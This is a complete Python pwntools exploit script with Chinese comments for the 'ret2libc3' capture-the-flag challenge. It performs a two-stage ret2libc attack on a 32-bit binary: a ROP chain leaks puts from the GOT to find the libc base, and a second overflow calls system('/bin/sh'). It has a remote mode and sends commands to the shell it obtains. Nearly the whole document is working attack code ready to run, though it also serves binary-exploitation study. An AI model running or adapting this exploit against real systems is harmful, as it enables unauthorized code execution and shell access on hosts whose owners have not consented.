#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc3 —— 两次劫持 + GOT 泄露 libc 基址（本题既无 system 也无 "/bin/sh"）。

赛题条件（32 位 / 动态链接 / NX / 无 Canary / 无 PIE / libc 开启 ASLR）：
    程序只调用了 puts/gets/scanf 等，没有 system@plt，也没有 "/bin/sh" 字符串，
    因此必须先用一次控制流劫持泄露 libc 中某个函数（puts）的真实地址。

两阶段流程：
    阶段 1：padding + puts@plt + main + puts@got
            -> 输出 puts 的真实地址（GOT 已被动态链接器填好），随后回到 main 继续读输入
    阶段 2：libc_base = puts_leak - libc.symbols["puts"]
            padding + libc_base + system + fake_ret + libc_base + "/bin/sh"
            -> system("/bin/sh")

关于 libc 版本：
    脚本通过 `ldd ret2libc3` 读取当前进程实际使用的 libc，保证偏移与运行环境一致；
    若设置了环境变量 LIBC=/path/to/libc.so.6 则优先使用指定 libc。

运行前提：python3 + pwntools；32 位运行库。
用法：python3 exp_ret2libc3.py
"""
from pathlib import Path
import os
import subprocess
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "ret2libc3"

context.clear(arch="i386")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 112            # 第一次溢出：main 第一次进入时的栈帧距离
STAGE2_OFFSET = int(os.environ.get("STAGE2_OFFSET", "104"))
# 第二次溢出偏移为什么是 104（而不是 112）：
#   main 的序言是 `and esp, 0xfffffff0; add esp, 0xffffff80; ...; lea eax,[esp+0x1c]`，
#   缓冲区到 saved ebp 的距离取决于“进入 main 时 esp 的对齐状态”。
#   第一次由 __libc_start_main 正常调用，esp%16==8 -> 偏移 0x6c+4=112；
#   第二次是我们用 ROP 返回地址进入 main，esp%16==0 -> 偏移变成 0x64+4=104。
#   这是“不要盲信静态反编译偏移，要用动态调试/试跑确认”的典型案例。
#   若环境不同导致偏移变化，可用 STAGE2_OFFSET=... 覆盖。


def runtime_libc(path: Path) -> str:
    """取当前环境为这个 ELF 实际加载的 libc 路径。"""
    if os.environ.get("LIBC"):
        return os.environ["LIBC"]
    out = subprocess.check_output(["ldd", str(path)], text=True)
    for line in out.splitlines():
        if "libc.so.6" in line:
            return line.split("=>")[1].split("(")[0].strip()
    raise RuntimeError("未找到 libc.so.6")


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    time.sleep(1.0)  # 等待目标真正进入 shell，避免把后续命令送进上一次 gets 的缓冲区
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    elf = ELF(str(BIN), checksec=False)
    libc_path = runtime_libc(BIN)
    libc = ELF(libc_path, checksec=False)
    log.info(f"使用 libc: {libc_path}")
    log.info(f"puts@plt={hex(elf.plt['puts'])} puts@got={hex(elf.got['puts'])} main={hex(elf.sym['main'])} libc_puts={hex(libc.sym['puts'])}")

    io = start()

    # ---------- 阶段 1：泄露 puts 的真实地址 ----------
    io.recvuntil(b"Can you find it !?")
    payload1 = flat(
        b"A" * OFFSET,
        elf.plt["puts"],   # 返回地址 -> puts@plt
        elf.sym["main"],   # puts 返回后重新回到 main，准备第二遍输入
        elf.got["puts"],   # puts 的参数：GOT 中保存的真实地址
    )
    assert b"\n" not in payload1
    io.sendline(payload1)

    leak = u32(io.recvn(4))
    io.recvline()  # 吃掉 puts 自动补的换行
    libc_base = leak - libc.sym["puts"]
    system = libc_base + libc.sym["system"]
    bin_sh = libc_base + next(libc.search(b"/bin/sh"))
    log.success(f"puts leak = {hex(leak)}  libc_base = {hex(libc_base)}")
    log.info(f"system = {hex(system)}  '/bin/sh' = {hex(bin_sh)}")

    # ---------- 阶段 2：system("/bin/sh") ----------
    io.recvuntil(b"Can you find it !?")
    payload2 = flat(
        b"A" * STAGE2_OFFSET,
        system,
        0xDEADBEEF,
        bin_sh,
    )
    assert b"\n" not in payload2
    io.sendline(payload2)
    get_shell(io)


if __name__ == "__main__":
    main()
